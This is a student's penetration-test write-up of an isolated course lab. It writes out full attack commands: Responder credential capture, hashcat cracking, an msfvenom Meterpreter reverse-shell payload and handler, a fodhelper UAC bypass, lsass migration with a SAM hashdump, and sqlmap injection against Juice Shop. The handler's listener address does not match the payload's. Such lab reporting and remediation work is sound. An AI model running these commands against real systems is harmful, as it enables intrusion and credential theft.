# Comprehensive Penetration Testing & Security Assessment of a Simulated Enterprise Network

**Course:** Ethical Hacking (EHG-235) — Texas College of Management & IT, Kathmandu (affiliated with Lincoln University College)
**Author:** Nabin Tiwari
**Environment:** Closed, isolated virtual lab (host-only network, `10.10.1.0/24`) — instructor-authorised targets only

> ⚠️ All activity in this write-up was performed exclusively against instructor-provided lab targets on an isolated network, with written permission. None of the techniques described were used against any system outside the lab.

---

## Overview

A full-scope, five-phase penetration test against a simulated enterprise network consisting of one attacker machine and four targets:

| Role | OS / Service | IP Address |
|---|---|---|
| Attacker | Kali Linux | 10.10.1.1 |
| Target 1 | Windows 11 | 10.10.1.8 |
| Target 2 | Ubuntu — Apache, MySQL, OWASP Juice Shop | 10.10.1.9 |
| Target 3 | Windows Server 2016 | 10.10.1.10 |
| Target 4 | Windows Server 2019 (Domain Controller) | 10.10.1.11 |

The engagement followed a standard external-to-internal methodology: **Reconnaissance → Vulnerability Analysis → Exploitation & Post-Exploitation → Web Application Testing → Detection & Reporting.**

**Result:** Full remote compromise of the Windows 11 host — credential capture → offline cracking → Meterpreter shell → UAC bypass → SAM credential dump — plus three confirmed OWASP Top 10 web application vulnerabilities (SQLi, IDOR, session hijacking) on the OWASP Juice Shop instance.

---

## Toolset

`Nmap` · `enum4linux` / `smbclient` · `snmpwalk` · `WhatWeb` / `curl` · `OpenVAS` · `Nessus Essentials` · `Nikto` · `Responder` · `Hashcat` · `Metasploit Framework` / `Meterpreter` · `MSFvenom` · `WinPEAS` · `Burp Suite` · `SQLMap` · `Snort`

---

## 1. Reconnaissance & Service Enumeration

**Host discovery:**
```
nmap -sn 10.10.1.0/24
```
![Host discovery](images/01-host-discovery.jpg)

**Port scanning** — a full SYN scan was run individually against each target since each host exposes a different service set:
```
nmap -sS -p- 10.10.1.8    # Windows 11
nmap -sS -p- 10.10.1.9    # Ubuntu
```
| Windows 11 | Ubuntu |
|---|---|
| ![Port scan Win11](images/02-portscan-win11.jpg) | ![Port scan Ubuntu](images/03-portscan-ubuntu.jpg) |

**Findings by host:**
- **Windows 11 (10.10.1.8):** FTP, HTTP, SMB, RDP — standard workstation footprint.
- **Windows Server 2016 (10.10.1.10):** adds SMTP, MSMQ, WinRM.
- **Windows Server 2019 (10.10.1.11):** DNS, Kerberos, LDAP, Global Catalog, WinRM — confirms it's the **Active Directory Domain Controller**, making it the highest-value target.

**SMB enumeration** (all Windows hosts):
```
enum4linux 10.10.1.8
smbclient -L \\10.10.1.8
```
![enum4linux SMB enumeration](images/04-enum4linux-smb.jpg)

Anonymous/null SMB sessions were rejected on all hosts — good practice that limits pre-auth information disclosure. NetBIOS name (`WIN11`), workgroup, and MAC address were still recoverable.

SNMP enumeration (`snmpwalk`) and web fingerprinting (`whatweb`/`curl`) were also run across targets to pull MIB tree data and identify the Apache/DVWA-Juice Shop stack on the Linux host.

---

## 2. Vulnerability Analysis

**Nmap NSE vulnerability + default scripts (all targets):**
```
sudo nmap -T5 -Pn -n -v -sS -sV --script "vuln OR default" --open -oA ./Nmapscan_assi 10.10.1.8,9,10,11
```
![Nmap vulnerability scripts](images/05-nmap-vuln-scripts.jpg)

| Host | Key Result | Risk |
|---|---|---|
| Windows 11 | IIS TRACE method enabled, SMB signing enabled-not-required | Medium |
| Ubuntu (Juice Shop) | Multiple Apache 2.4.52 / OpenSSH 8.9p1 CVEs, incl. Critical (CVSS 9.8) | **Critical** |
| Windows Server 2016 | TRACE method enabled, SMTP not vulnerable to CVE-2010-4344 | Medium |
| Windows Server 2019 | No critical CVEs via NSE — AD services confirmed | Low |

**OpenVAS full scan (all targets):**

![OpenVAS scan](images/06-openvas-scan.jpg)

**Nikto web scan (Ubuntu / Juice Shop):**
```
nikto -h http://10.10.1.9
```
![Nikto web scan](images/07-nikto-scan.jpg)

Flagged an outdated Apache build, missing `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`, ETag info disclosure (CVE-2003-1418), and OPTIONS method exposure.

**Nessus Essentials (advanced scan, all targets):**

![Nessus scan](images/08-nessus-scan.jpg)

Nessus found 27–37 issues per host. The standout: **Microsoft Message Queuing RCE / QueueJumper (CVE-2023-21554, CVSS 9.8)** — Critical on **both** Windows Server 2016 and Windows Server 2019. Ubuntu also carried the CUPS `cups-browsed` unauthenticated printer registration bug (CVE-2024-47176, CVSS 8.3).

**Manual verification** — confirming the Nikto "missing security headers" finding wasn't a false positive:
```
curl -I http://10.10.1.9
```
![Manual header verification](images/09-manual-verification-headers.jpg)

### Top vulnerabilities by severity

| Vulnerability | Host | CVE | CVSS | Severity |
|---|---|---|---|---|
| MSMQ RCE (QueueJumper) | Win Server 2016 | CVE-2023-21554 | 9.8 | Critical |
| MSMQ RCE (QueueJumper) | Win Server 2019 | CVE-2023-21554 | 9.8 | Critical |
| CUPS cups-browsed unauth. printer registration | Ubuntu | CVE-2024-47176 | 8.3 | High |
| HTTP TRACE method enabled | Windows 11 | CWE-16 | N/A | Medium |
| Missing HTTP security headers | Ubuntu | OWASP Misconfig | N/A | Medium |

---

## 3. Exploitation & Post-Exploitation — Windows 11

Full compromise chain against the Windows 11 workstation:

**Step 1 — Capture NTLMv2 credentials via LLMNR/NBT-NS poisoning**
```
sudo python2.7 Responder.py -I ens33 -wrf
```
Windows falls back to LLMNR/NetBIOS name resolution when DNS fails — Responder answers those broadcasts and captures the resulting NTLMv2 authentication challenge.

![NTLMv2 capture with Responder](images/10-ntlmv2-capture-responder.jpg)

**Step 2 — Offline password cracking**
```
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt.gz
```
![Password cracking with Hashcat](images/11-password-cracking-hashcat.jpg)

**Step 3 — Build the Meterpreter payload**
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.1.1 LPORT=4444 -f exe -o test.exe
```
![MSFvenom payload creation](images/12-msfvenom-payload.jpg)

**Step 4 — Catch the reverse shell**
```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.247.1
set LPORT 444
run
```
`Meterpreter session 1 opened` ✅

![Meterpreter session established](images/13-meterpreter-session.jpg)

**Privilege escalation — enumeration with WinPEAS**
```
upload winpeas.exe shell
winpeas.exe
```
![WinPEAS enumeration](images/14-winpeas-enum.jpg)

**Privilege escalation — UAC bypass**
```
use exploit/windows/local/bypassuac_fodhelper
set SESSION 1
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.247.1
set LPORT 444
run
```
`Meterpreter session 2 opened` — elevated session obtained.

![UAC bypass via bypassuac_fodhelper](images/15-uac-bypass.jpg)

**Credential dumping (SAM database)**
```
getuid
ps | grep lsass.exe
migrate <lsass_pid>
background
use post/windows/gather/hashdump
set SESSION 1
run
```
Session migrated into `lsass.exe` for sufficient privileges, boot key (SYSKEY) retrieved, SAM database decrypted, NTLM hashes extracted for all local accounts.

![Credential dumping via Hashdump](images/16-credential-dumping-hashdump.jpg)

---

## 4. Web Application Attacks — OWASP Juice Shop (10.10.1.9)

*OWASP Juice Shop was substituted for DVWA with instructor approval, as a more modern OWASP Top 10 target.*

**Intercepting & modifying a login request (Burp Suite):**

![Burp Suite intercepting the login request](images/17-burpsuite-login-intercept.jpg)

**Parameter tampering / IDOR** — the `basketId` parameter in `/rest/basket/{id}` was manually changed in Burp Repeater to another user's basket ID, demonstrating a missing server-side authorization check.

![IDOR via basketId tampering](images/18-idor-basketid.jpg)

**SQL Injection:**
```
sqlmap -u "http://localhost:3000/rest/products/search?q=test" --dbs
```
![SQLMap injection attempt](images/19-sqlmap-injection.jpg)

SQLMap didn't fully enumerate the DB automatically, but manual testing in Burp triggered a `SQLITE_ERROR` — confirming the injection was real even though automated extraction failed.

**Session hijacking** — a captured JWT was replayed in a separate browser via Burp Repeater; the server accepted it without re-authentication, confirming the app doesn't bind sessions to a specific client.

---

## 5. Key Findings & Remediation

| Finding | Risk | Remediation |
|---|---|---|
| MSMQ RCE (QueueJumper) — Server 2016 & 2019 | Critical | Patch immediately; disable MSMQ if unused |
| Unauthenticated credential capture via LLMNR/NBT-NS | Critical (led to full compromise) | Disable LLMNR/NetBIOS, enforce SMB signing, deploy strong password policy |
| SQL Injection (Juice Shop) | High | Parameterised queries / prepared statements, least-privilege DB accounts |
| IDOR on basket endpoint | High | Server-side authorization checks on every object reference |
| Session hijacking via JWT replay | Medium | HttpOnly/Secure/SameSite cookies, HTTPS, session binding, token expiry |
| Missing HTTP security headers | Medium | CSP, HSTS, X-Content-Type-Options, Referrer-Policy, Permissions-Policy |
| CUPS cups-browsed unauth. registration | High | Patch/disable `cups-browsed` |

**Top-line remediation priorities:** patch MSMQ and CUPS immediately; disable LLMNR/NBT-NS and enforce SMB signing to close the credential-capture path that led to full compromise; move the web app to parameterised queries and server-side authorization checks; enforce MFA and strong password policy; deploy Snort/IDS monitoring and run recurring vulnerability scans.

---

## Conclusion

This assessment showed that the lab's security posture varied significantly by host. The Windows Server builds carried the most severe unpatched CVEs (QueueJumper), while Windows 11 was fully compromised end-to-end starting from a single unauthenticated network protocol weakness (LLMNR/NBT-NS) — no exploit was even required to gain initial credentials. The Ubuntu/Juice Shop host demonstrated that modern web apps still fall to classic OWASP Top 10 issues when server-side validation is skipped. Automated scanners (Nessus, Nmap NSE, Nikto, OpenVAS) were effective at surfacing candidate issues quickly, but manual verification (Burp Suite, curl, Metasploit) was necessary in several cases to confirm real exploitability and rule out false positives — reinforcing that a real assessment needs both.

---

## Disclaimer

All testing described here was performed **only within an authorised, closed virtual lab environment** using systems provided for educational purposes, with written instructor permission. No techniques in this repository were used against any system outside that lab. This write-up is shared for educational/portfolio purposes only.

---

## Author

**Nabin Tiwari** — BSc (Hons) Cyber Security & Networking Technology, Texas College of Management & IT, Kathmandu
🔗 [tiwarinabin.com.np](https://tiwarinabin.com.np) · [blog.tiwarinabin.com.np](https://blog.tiwarinabin.com.np) · [GitHub](https://github.com/tiwarinabin)
